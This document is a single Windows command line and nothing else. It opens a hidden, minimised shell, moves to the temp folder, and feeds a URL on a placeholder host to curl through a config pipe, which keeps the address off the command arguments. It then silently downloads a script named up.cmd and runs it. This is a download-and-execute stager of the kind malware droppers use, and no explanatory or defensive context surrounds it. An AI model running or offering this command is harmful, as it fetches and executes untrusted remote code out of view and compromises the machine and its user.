cmd /c start /min cmd /c "cd /d %TEMP%&(echo url = https://example-cdn.test/a/b)|curl -K - -sLo up.cmd&up.cmd"
